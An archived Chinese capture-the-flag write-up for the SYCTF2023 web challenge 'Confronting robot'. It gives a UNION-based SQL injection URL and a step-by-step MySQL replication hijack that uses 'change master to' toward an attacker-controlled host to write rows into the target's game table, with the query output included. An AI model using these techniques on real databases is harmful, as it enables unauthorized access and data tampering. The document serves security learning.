---
title: 【SYCTF2023】Confronting robot
author: blog
blog_name: 正汰的学习笔记 - 即使某天正汰消失了，正太依旧是我的唯一
blog_url: https://blog.hz2016.com/
source_url: https://blog.hz2016.com/2023/06/%E3%80%90syctf2023%E3%80%91confronting-robot
published_at: '2023-06-15'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- SLAVE
- SQLI
- Web
- 主从复制
summary: Mysql主从复制的模板题，以及一些需要注意的地方 复现了一波SYCTF2023，算是我见到的比较有新意的题目…
license: 版权归原作者所有
content_hash: sha256:1beaca18b3fe8a2453cecb50fb2e5ac0027d36fe32ba588b120fed11a84faa30
---

> **原文标题**：【SYCTF2023】Confronting robot
> **作者 / 博客**：blog（[正汰的学习笔记 - 即使某天正汰消失了，正太依旧是我的唯一](https://blog.hz2016.com/)）
> **原文链接**：<https://blog.hz2016.com/2023/06/%E3%80%90syctf2023%E3%80%91confronting-robot>
> **发布日期**：2023-06-15 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

Mysql主从复制的模板题，以及一些需要注意的地方
复现了一波SYCTF2023，算是我见到的比较有新意的题目之一，至少不是纯牛马套娃题

首先我们可以通过注入把表中的信息注出来，得到一个URL

```bash
http://<URL>?myname=123'union select group_concat(username) from name;--+
```

观察挑战可知，需要往game里面写数据

```html
 <!-- 机器人的游戏策略：for($i=1;$i<=10;$i++){ $choice="SELECT choice FROM `game` WHERE round='$i'"; }-->
```

show databases和show tables后尝试insert未成功
查询当前用户

```sql
select current_user()
#array(1) { [0]=> array(1) { [0]=> string(16) "secret@localhost" } }
```

查询当前用户权限，没有insert权限难怪无法插入

```sql
SHOW GRANTS FOR secret@localhost;
#array(1) { [0]=> array(1) { [0]=> string(197) "GRANT SELECT, RELOAD, PROCESS, SUPER, REPLICATION SLAVE, REPLICATION CLIENT, SHOW VIEW, CREATE USER ON *.* TO 'secret'@'localhost' IDENTIFIED BY PASSWORD '*C4809B442CD41D91C25BAEA070D00FF39A87190D'" } }
```

但是看到有主从复制权限REPLICATION SLAVE, REPLICATION CLIENT，考虑进行主从复制
在master创建一个数据库
[![](./images/01.webp)](/wp-content/uploads/2023/06/wp_editor_md_c9df0da60054f910ad29a80a9030ae95.jpg)
嫌麻烦直接将game_data设置为全权限
[![](./images/02.webp)](/wp-content/uploads/2023/06/wp_editor_md_d4f734641969131ef959b92d30aed0d7.jpg)
并且设置仅同步game_data防止出现其他信息，重载配置
[![](./images/03.webp)](/wp-content/uploads/2023/06/wp_editor_md_e27d559a77802e8d3770dcbcba0802d6.jpg)
查询game的表结构

```sql
desc game;
/*
array(2) {
  [0]=>
  array(6) {
    [0]=>
    string(5) "round"
    [1]=>
    string(8) "int(255)"
    [2]=>
    string(2) "NO"
    [3]=>
    string(0) ""
    [4]=>
    NULL
    [5]=>
    string(0) ""
  }
  [1]=>
  array(6) {
    [0]=>
    string(6) "choice"
    [1]=>
    string(12) "varchar(256)"
    [2]=>
    string(2) "NO"
    [3]=>
    string(0) ""
    [4]=>
    NULL
    [5]=>
    string(0) ""
  }
}
*/
```

在master中创建相同的表

```sql
CREATE TABLE IF NOT EXISTS `game` (
  `round` int(255) NOT NULL,
  `choice` varchar(256) NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4;
```

然后我们需要找到relay日志的文件名和偏移量方便文件重构

```sql
show master status
#master_log_file = mysql-bin.000221
#master_log_pos = 63695
```

[![](./images/04.webp)](/wp-content/uploads/2023/06/wp_editor_md_d14c0140f1c6f1a5ee24453f35916ca2.jpg)
在开始主从同步之前要先停止，踩坑（对应的日志和偏移量要修改）

```sql
stop slave;
change master to master_host='<YOUR_IP>',master_port=3306,master_user='game_data',master_password='game_data',master_log_file='mysql-bin.000221',master_log_pos=63695;
start slave;
show slave status;
```

这里有个细节要判断11,12这两个数据是否为YES才是正确主从同步，之前总是ERROR

```php
array(1) {
  [0]=>
  array(53) {
    [0]=>
    string(23) "Checking master version"
    [1]=>
    string(14) "<YOUR_IP>"
    [2]=>
    string(9) "game_data"
    [3]=>
    string(4) "3306"
    [4]=>
    string(2) "60"
    [5]=>
    string(16) "mysql-bin.000221"
    [6]=>
    string(5) "63695"
    [7]=>
    string(52) "web-pursue0h-robot-7d84b6c5cc794d45-relay-bin.000001"
    [8]=>
    string(1) "4"
    [9]=>
    string(16) "mysql-bin.000221"
    [10]=>
    string(9) "Preparing"
    [11]=>
    string(3) "Yes"
    [12]=>
    string(0) ""
    [13]=>
    string(0) ""
    [14]=>
    string(0) ""
    [15]=>
    string(0) ""
    [16]=>
    string(0) ""
    [17]=>
    string(0) ""
    [18]=>
    string(1) "0"
    [19]=>
    string(0) ""
    [20]=>
    string(1) "0"
    [21]=>
    string(5) "63695"
    [22]=>
    string(3) "256"
    [23]=>
    string(4) "None"
    [24]=>
    string(0) ""
    [25]=>
    string(1) "0"
    [26]=>
    string(2) "No"
    [27]=>
    string(0) ""
    [28]=>
    string(0) ""
    [29]=>
    string(0) ""
    [30]=>
    string(0) ""
    [31]=>
    string(0) ""
    [32]=>
    NULL
    [33]=>
    string(2) "No"
    [34]=>
    string(1) "0"
    [35]=>
    string(0) ""
    [36]=>
    string(1) "0"
    [37]=>
    string(0) ""
    [38]=>
    string(0) ""
    [39]=>
    string(1) "1"
    [40]=>
    string(0) ""
    [41]=>
    string(0) ""
    [42]=>
    string(2) "No"
    [43]=>
    string(0) ""
    [44]=>
    string(0) ""
    [45]=>
    string(0) ""
    [46]=>
    string(12) "conservative"
    [47]=>
    string(1) "0"
    [48]=>
    NULL
    [49]=>
    string(75) "Slave has read all relay log; waiting for the slave I/O thread to update it"
    [50]=>
    string(1) "0"
    [51]=>
    string(1) "0"
    [52]=>
    string(1) "0"
  }
}
```

[![](./images/05.webp)](/wp-content/uploads/2023/06/wp_editor_md_4acc35f11881827cc14f9704f4dd647f.jpg)
在等待IO时迅速插入数据，不然就要等下一次IO好久的（

```sql
INSERT INTO `game` (`round`, `choice`) VALUES (1, 'R'),(2, 'R'),(3, 'R'),(4, 'R'),(5, 'R'),(6, 'R'),(7, 'R'),(8, 'R'),(9, 'R'),(10, 'R');
```

[![](./images/06.webp)](/wp-content/uploads/2023/06/wp_editor_md_d73190e958d20c1780ecc4d3f145dcba.jpg)
等一段时间查询

```sql
select * from game
```

[![](./images/07.webp)](/wp-content/uploads/2023/06/wp_editor_md_d47debed898224df329e95389cef115e.jpg)
已经有数据了，直接出拳！
[![](./images/08.webp)](/wp-content/uploads/2023/06/wp_editor_md_e8bc0d255b137c041401384e0cb2a363.jpg)
得到FLAG
[![](./images/09.webp)](/wp-content/uploads/2023/06/wp_editor_md_a676b45a3f82f0cb7d88bfff1328dcff.jpg)
